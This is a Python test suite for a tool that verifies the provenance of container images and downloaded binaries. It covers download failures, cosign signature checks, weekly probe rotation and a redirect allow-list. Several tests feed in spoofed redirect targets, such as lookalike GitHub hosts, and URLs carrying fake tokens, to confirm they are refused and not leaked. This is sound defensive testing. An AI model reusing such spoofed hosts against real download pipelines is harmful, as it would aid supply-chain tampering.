    assert pull_request(kubectl) == [f"{KUBECTL} sha256:{KUBECTL_SHA}: no download cap for dl.k8s.io/release"]
    assert served.requested == []
    assert cosign.calls() == []


@pytest.mark.parametrize(
    ("cut", "reason"),
    [
        (http.client.IncompleteRead(b"kube", 10), "IncompleteRead: IncompleteRead(4 bytes read, 10 more expected)"),
        (
            ConnectionResetError(54, "Connection reset by peer"),
            "ConnectionResetError: [Errno 54] Connection reset by peer",
        ),
    ],
)
def test_a_download_cut_off_mid_stream_fails_with_its_url(kubectl, cosign, served, cut, reason):
    served.cut = cut
    served.route(KUBECTL, KUBECTL_BYTES, served=served)
    commit(kubectl, {"tools/Dockerfile": KUBECTL_ADD.format(digest=KUBECTL_SHA)})
    assert pull_request(kubectl) == [f"{KUBECTL}: cannot download: {reason}"]
    assert cosign.calls() == []
    assert list(served.temporary.iterdir()) == []


def test_a_dripping_download_stops_at_the_deadline(tmp_path, served):
    served.route(KUBECTL, b"x" * 200, delay=0.05, size=1)
    started = time.monotonic()
    with pytest.raises(TimeoutError):
        verify_provenance.fetch(KUBECTL, tmp_path / "artifact", 10_000, time.monotonic() + 0.5)
    assert time.monotonic() - started < 2


def test_a_download_redirected_to_http_fails_without_printing_the_redirect(kubectl, cosign, served, capsys):
    served.route(KUBECTL, KUBECTL_BYTES, final="http://mirror.example/kubectl?jwt=token&sig=secret")
    commit(kubectl, {"tools/Dockerfile": KUBECTL_ADD.format(digest=KUBECTL_SHA)})
    assert verify_provenance.main(["--root", str(kubectl), "--mode", "pr", "--base", "HEAD^1"]) == 1
    printed = capsys.readouterr()
    assert printed.err == f"{KUBECTL}: was redirected away from https\n"
    assert "secret" not in printed.out + printed.err


def test_a_redirect_with_signed_query_text_stays_out_of_every_error(kubectl, cosign, served, capsys):
    final = "https://dl.k8s.io/assets/kubectl?jwt=token&sig=secret&se=1"
    served.route(KUBECTL, b"other bytes", final=final)
    commit(kubectl, {"tools/Dockerfile": KUBECTL_ADD.format(digest=KUBECTL_SHA)})
    assert verify_provenance.main(["--root", str(kubectl), "--mode", "pr", "--base", "HEAD^1"]) == 1
    printed = capsys.readouterr()
    assert printed.err.startswith(f"{KUBECTL} sha256:{KUBECTL_SHA}: downloaded sha256 ")
    assert not [part for part in ("jwt", "secret", "assets") if part in printed.out + printed.err]


def test_a_download_that_ends_on_a_host_off_the_allow_list_fails_without_printing_the_redirect(
    kubectl, cosign, served, capsys
):
    served.route(KUBECTL, KUBECTL_BYTES, final="https://objects.example/kubectl?jwt=token&sig=secret")
    commit(kubectl, {"tools/Dockerfile": KUBECTL_ADD.format(digest=KUBECTL_SHA)})
    assert verify_provenance.main(["--root", str(kubectl), "--mode", "pr", "--base", "HEAD^1"]) == 1
    printed = capsys.readouterr()
    assert printed.err == f"{KUBECTL}: was redirected to objects.example, which is not an allowed download host\n"
    assert "secret" not in printed.out + printed.err
    assert cosign.calls() == []


class Counted(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.server.hits.append(self.path)
        self.send_response(200)
        self.send_header("Content-Length", "2")
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, *args):
        pass


class Redirecting(Counted):
    def do_GET(self):
        self.server.hits.append(self.path)
        self.send_response(302)
        self.send_header("Location", self.server.location)
        self.send_header("Content-Length", "0")
        self.end_headers()


def serving(handler):
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
    server.hits = []
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


@pytest.fixture
def redirect():
    target = serving(Counted)
    origin = serving(Redirecting)
    yield origin, target
    for server in (origin, target):
        server.shutdown()
        server.server_close()


@pytest.mark.parametrize(
    ("location", "reason"),
    [
        ("http://127.0.0.1:{port}/target?sig=secret", "was redirected away from https"),
        (
            "https://localhost:{port}/target?sig=secret",
            "was redirected to localhost, which is not an allowed download host",
        ),
        ("https://127.0.0.1:{port}/target?sig=secret", "was redirected to a host written with a port or user name"),
        ("https://user@127.0.0.1/target?sig=secret", "was redirected to a host written with a port or user name"),
    ],
)
def test_a_redirect_hop_off_https_or_the_allow_list_is_never_requested(
    monkeypatch, tmp_path, redirect, location, reason
):
    for name in ("http_proxy", "https_proxy", "HTTP_PROXY", "HTTPS_PROXY", "all_proxy", "ALL_PROXY"):
        monkeypatch.delenv(name, raising=False)
    origin, target = redirect
    origin.location = location.format(port=target.server_port)
    url = f"http://127.0.0.1:{origin.server_port}/kubectl"
    with pytest.raises(CheckError) as raised:
        verify_provenance.fetch(url, tmp_path / "artifact", 10_000, time.monotonic() + 10)
    assert str(raised.value) == f"{url}: {reason}"
    assert origin.hits == ["/kubectl"]
    assert target.hits == []
    assert not (tmp_path / "artifact").exists()


GITHUB_RELEASE = "https://github.com/a/b/releases/download/v1.0/x"
RELEASE_ASSET = "https://release-assets.githubusercontent.com/asset?sig=x"


def test_a_redirect_hop_from_github_to_the_release_asset_host_is_followed():
    handler = verify_provenance.AllowedRedirects(GITHUB_RELEASE)
    request = urllib.request.Request(GITHUB_RELEASE)
    followed = handler.redirect_request(request, io.BytesIO(), 302, "Found", email.message.Message(), RELEASE_ASSET)
    assert followed.full_url == RELEASE_ASSET


@pytest.mark.parametrize(
    ("url", "hop", "reason"),
    [
        (GITHUB_RELEASE, "https://github.com:8443/x", "was redirected to a host written with a port or user name"),
        (GITHUB_RELEASE, "https://github.com:443/x", "was redirected to a host written with a port or user name"),
        (GITHUB_RELEASE, "https://github.com:/x", "was redirected to a host written with a port or user name"),
        (GITHUB_RELEASE, "https://user@github.com/x", "was redirected to a host written with a port or user name"),
        (GITHUB_RELEASE, "https://u:p@github.com/x", "was redirected to a host written with a port or user name"),
        (
            GITHUB_RELEASE,
            "https://user@release-assets.githubusercontent.com/x",
            "was redirected to a host written with a port or user name",
        ),
        (GITHUB_RELEASE, "https://github.com.evil/x", "was redirected to github.com.evil, which is not an allowed"),
        (GITHUB_RELEASE, "https://github.com./x", "was redirected to github.com., which is not an allowed"),
        (KUBECTL, RELEASE_ASSET, "was redirected to release-assets.githubusercontent.com, which is not an allowed"),
        (KUBECTL, "https://cdn.dl.k8s.io/x", "was redirected to cdn.dl.k8s.io, which is not an allowed"),
    ],
)
def test_a_redirect_hop_with_a_port_user_name_or_other_host_is_an_error(url, hop, reason):
    assert verify_provenance.redirect_error(url, hop).startswith(f"{url}: {reason}")


@pytest.mark.parametrize("hop", ["https://github.com/a/b/x", "https://GITHUB.COM/a/b/x", RELEASE_ASSET])
def test_a_redirect_hop_on_the_same_host_or_the_github_asset_host_is_allowed(hop):
    assert verify_provenance.redirect_error(GITHUB_RELEASE, hop) is None


@pytest.mark.parametrize(
    ("error", "reason"),
    [
        (urllib.error.HTTPError(KUBECTL + ".sig", 404, "Not Found", {}, None), "HTTPError: HTTP Error 404: Not Found"),
        (urllib.error.URLError("no route"), "URLError: <urlopen error no route>"),
        (http.client.RemoteDisconnected("closed"), "RemoteDisconnected: closed"),
        (http.client.BadStatusLine("x"), "BadStatusLine: x"),
    ],
)
def test_a_signature_file_that_cannot_be_downloaded_names_its_url(kubectl, cosign, served, error, reason):
    def missing():
        raise error

    served.routes[KUBECTL + ".sig"] = missing
    commit(kubectl, {"tools/Dockerfile": KUBECTL_ADD.format(digest=KUBECTL_SHA)})
    assert pull_request(kubectl) == [f"{KUBECTL}.sig: cannot download: {reason}"]
    assert cosign.calls() == []
    assert list(served.temporary.iterdir()) == []


def test_a_signed_download_marked_unsigned_in_head_fails_without_a_download(kubectl, cosign, served):
    head = POLICY_TEXT.replace(BUSYBOX, BUSYBOX + ']\nblob = ["dl.k8s.io/release"')
    commit(kubectl, {verify_provenance.POLICY: head, "tools/Dockerfile": KUBECTL_ADD.format(digest=KUBECTL_SHA)})
    assert pull_request(kubectl) == [
        f"{KUBECTL} sha256:{KUBECTL_SHA}: a signed upstream cannot become unsigned in a pull request; owner bypass"
    ]
    assert served.requested == []
    assert cosign.calls() == []


def overlap(intervals):
    events = sorted([(start, 1) for start, _ in intervals] + [(end, -1) for _, end in intervals])
    active = peak = 0
    for _, change in events:
        active += change
        peak = max(peak, active)
    return peak


def test_all_runs_image_checks_on_a_bounded_pool_and_reports_in_a_fixed_order(kubectl, cosign, served):
    digests = [hashlib.sha256(str(number).encode()).hexdigest() for number in range(7)]
    commit(
        kubectl,
        {
            f"gateway{number}.yaml": f"services:\n  gateway:\n    image: {GATEWAY}:v1.8.{number}@sha256:{digest}\n"
            for number, digest in enumerate(digests)
        },
    )
    cosign.install({"verify-blob": 0, "verify": 12}, hold=0.3)
    first = verify_provenance.verify(kubectl, "all", None, 0)
    assert 1 < overlap([(call["start"], call["end"]) for call in cosign.calls()]) <= verify_provenance.IMAGE_WORKERS
    pins = sorted(
        [Pin("image", GATEWAY, "v1.8.1", NODE)]
        + [Pin("image", GATEWAY, f"v1.8.{number}", digest) for number, digest in enumerate(digests)],
        key=str,
    )
    assert [problem.split(": no signature by ")[0] for problem in first] == [
        f"{KUBECTL} sha256:{NODE}: downloaded sha256 {KUBECTL_SHA}, pinned {NODE}",
        *(str(pin) for pin in pins),
    ]
    assert verify_provenance.verify(kubectl, "all", None, 0) == first


def test_all_runs_downloads_on_a_bounded_pool_and_fetches_each_once(kubectl, cosign, served):
    files = {}
    for number in range(5):
        url = KUBECTL.replace("v1.37.3", f"v1.37.{number + 4}")
        body = f"kubectl {number}".encode()
        served.route(url, body, delay=0.1, served=served)
        served.route(url + ".sig", b"sig")
        served.route(url + ".cert", b"cert")
        add = f"ADD --checksum=sha256:{hashlib.sha256(body).hexdigest()} {url} /k{number}\n"
        files[f"tools{number}/Dockerfile"] = add
        files[f"again{number}/Dockerfile"] = add
    commit(kubectl, {"tools/Dockerfile": None, **files})
    assert verify_provenance.verify(kubectl, "all", None, 0) == []
    assert 1 < served.peak <= verify_provenance.DOWNLOAD_WORKERS
    artifacts = [url for url in served.requested if url.endswith("/kubectl")]
    assert sorted(artifacts) == sorted(set(artifacts)) and len(artifacts) == 5


PYTHON = f"python:3.13.18-slim@sha256:{NODE}"
NOW_SIGNED = f"{PYTHON}: upstream now signs this image; record its signer in {verify_provenance.POLICY}"


def weekly(repo, week=0):
    return verify_provenance.verify(repo, "weekly", None, week)


@pytest.mark.parametrize(
    ("codes", "stderr", "expected"),
    [
        ({"regexp": 10}, "", []),
        ({}, "", [NOW_SIGNED]),
        (
            {"regexp": 1},
            "registry said 500",
            [f"{PYTHON}: cannot tell whether upstream signs this image: cosign exit 1: registry said 500"],
        ),
    ],
)
def test_weekly_probes_unsigned_images_and_skips_signed_pins(repository, cosign, codes, stderr, expected):
    cosign.install(codes, stderr=stderr)
    assert weekly(repository) == expected
    assert cosign.argv() == [probe_argv(f"python@sha256:{NODE}")]


def test_weekly_reports_pins_with_no_policy_entry(repository, cosign):
    cosign.install({"regexp": 10})
    commit(repository, {"tools/Dockerfile": f"FROM node:24.12.0-slim@sha256:{ARBITRARY}\n"})
    assert weekly(repository) == [
        f"tools/Dockerfile: node:24.12.0-slim@sha256:{ARBITRARY}: no entry in {verify_provenance.POLICY}"
    ]
    assert cosign.argv() == [probe_argv(f"python@sha256:{NODE}")]


def test_weekly_never_probes_or_downloads_blobs_or_npm_packages(kubectl, cosign, trusted, monkeypatch):
    monkeypatch.setattr(verify_provenance, "urlopen", lambda *args, **kwargs: pytest.fail("downloaded"))
    cosign.install({"regexp": 10})
    policy = POLICY_TEXT + 'npm = ["left-pad"]\n' + SIGNED_BLOB
    trusted.write_text(policy)
    lock = (
        '{"lockfileVersion": 3, "packages": {"": {}, "node_modules/left-pad": {"version": "1.3.0",'
        ' "integrity": "sha512-x", "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz"}}}\n'
    )
    commit(kubectl, {verify_provenance.POLICY: policy, "web/package-lock.json": lock})
    assert weekly(kubectl) == []
    assert cosign.argv() == [probe_argv(f"python@sha256:{NODE}")]


def unsigned_pins(count):
    return [Pin("image", f"library/image{number:02}", "1.0", NODE) for number in range(count)]


@pytest.mark.parametrize(
    ("week", "numbers"),
    [(0, [0, 1, 2, 3, 4]), (1, [5, 6, 7, 8, 9]), (2, [10, 11, 0, 1, 2]), (3, [3, 4, 5, 6, 7])],
)
def test_rotation_probes_a_weekly_slice_that_wraps(week, numbers):
    pins = unsigned_pins(12)
    assert verify_provenance.rotation(list(reversed(pins)), week) == [pins[number] for number in numbers]


def probe_keys(pins):
    return {(verify_provenance.canonical_image(pin.name), pin.digest) for pin in pins}


@pytest.mark.parametrize(("names", "start"), [(12, 0), (12, 3), (11, 7), (6, 2), (25, 1), (1, 0), (1, 4)])
def test_rotation_probes_at_most_the_budget_and_every_digest_within_its_weeks(names, start):
    pins = unsigned_pins(names)
    pins += [Pin("image", pins[0].name, f"2.{number}", f"{number:064x}") for number in range(9)]
    pins += [Pin("image", "docker.io/" + pins[-1].name, f"3.{number}", f"{number + 100:064x}") for number in range(9)]
    pins += [Pin("image", pins[0].name, f"4.{number}", f"{number:064x}") for number in range(9)]
    total = len(probe_keys(pins))
    weeks = -(-total // verify_provenance.PROBES_PER_WEEK)
    probed = [verify_provenance.rotation(pins, week) for week in range(start, start + weeks)]
    assert all(len(week) == len(probe_keys(week)) == verify_provenance.PROBES_PER_WEEK for week in probed)
    assert set().union(*(probe_keys(week) for week in probed)) == probe_keys(pins)


def test_rotation_caps_many_tags_under_one_name_at_the_budget():
    pins = [Pin("image", "library/python", f"3.{number}", f"{number:064x}") for number in range(40)]
    weeks = [verify_provenance.rotation(pins, week) for week in range(8)]
    assert all(len(week) == verify_provenance.PROBES_PER_WEEK for week in weeks)
    assert {pin.digest for week in weeks for pin in week} == {pin.digest for pin in pins}


def test_rotation_probes_a_digest_once_however_many_tags_name_it():
    pins = [Pin("image", name, tag, NODE) for name in ("python", "docker.io/library/python") for tag in ("3", "3.13")]
    assert verify_provenance.rotation(pins, 0) == [Pin("image", "docker.io/library/python", "3", NODE)]


def test_rotation_moves_across_names_before_a_second_digest_of_one_name():
    pins = unsigned_pins(3) + [Pin("image", "library/image00", "2.0", ARBITRARY)]
    assert verify_provenance.rotation(pins, 0) == [*unsigned_pins(3), pins[-1]]


@pytest.mark.parametrize("count", [1, 5])
def test_rotation_probes_every_image_when_there_are_few(count):
    pins = unsigned_pins(count)
    assert verify_provenance.rotation(pins + pins, 7) == pins


def test_weekly_probes_only_this_weeks_slice(repository, cosign, trusted):
    cosign.install({"regexp": 10})
    names = [f"library/image{number:02}" for number in range(7)]
    policy = POLICY_TEXT.replace(BUSYBOX, ", ".join([BUSYBOX, *(f'"docker.io/{name}"' for name in names)]))
    files = {f"images/{name}.Dockerfile": f"FROM {name}:1.0@sha256:{NODE}\n" for name in names}
    commit(repository, {"Dockerfile": None, verify_provenance.POLICY: policy, **files})
    trusted.write_text(policy)
    assert weekly(repository, 1) == []
    assert sorted(cosign.argv()) == [probe_argv(f"{name}@sha256:{NODE}") for name in [*names[:3], *names[5:]]]


def test_main_runs_weekly_with_the_utc_epoch_week(monkeypatch):
    seen = []
    monkeypatch.setattr(verify_provenance, "verify", lambda *args: seen.append(args) or [])
    assert verify_provenance.main(["--mode", "weekly"]) == 0
    assert seen == [(verify_provenance.ROOT, "weekly", None, (datetime.now(UTC).date() - date(1970, 1, 1)).days // 7)]


def test_every_upstream_in_the_signer_policy_has_one_row_in_the_d12_table():
    decisions = (ROOT / "docs" / "DECISIONS.md").read_text()
    section = decisions.split("\n## D12. ", 1)[1].split("\n## ", 1)[0]
    rows = [line.split(" | ") for line in section.splitlines() if line.startswith("| `")]
    listed = Counter((kind, name) for names, kind, *_ in rows for name in re.findall(r"`([^`]+)`", names))
    assert listed == Counter(verify_provenance.base_policy().keys())
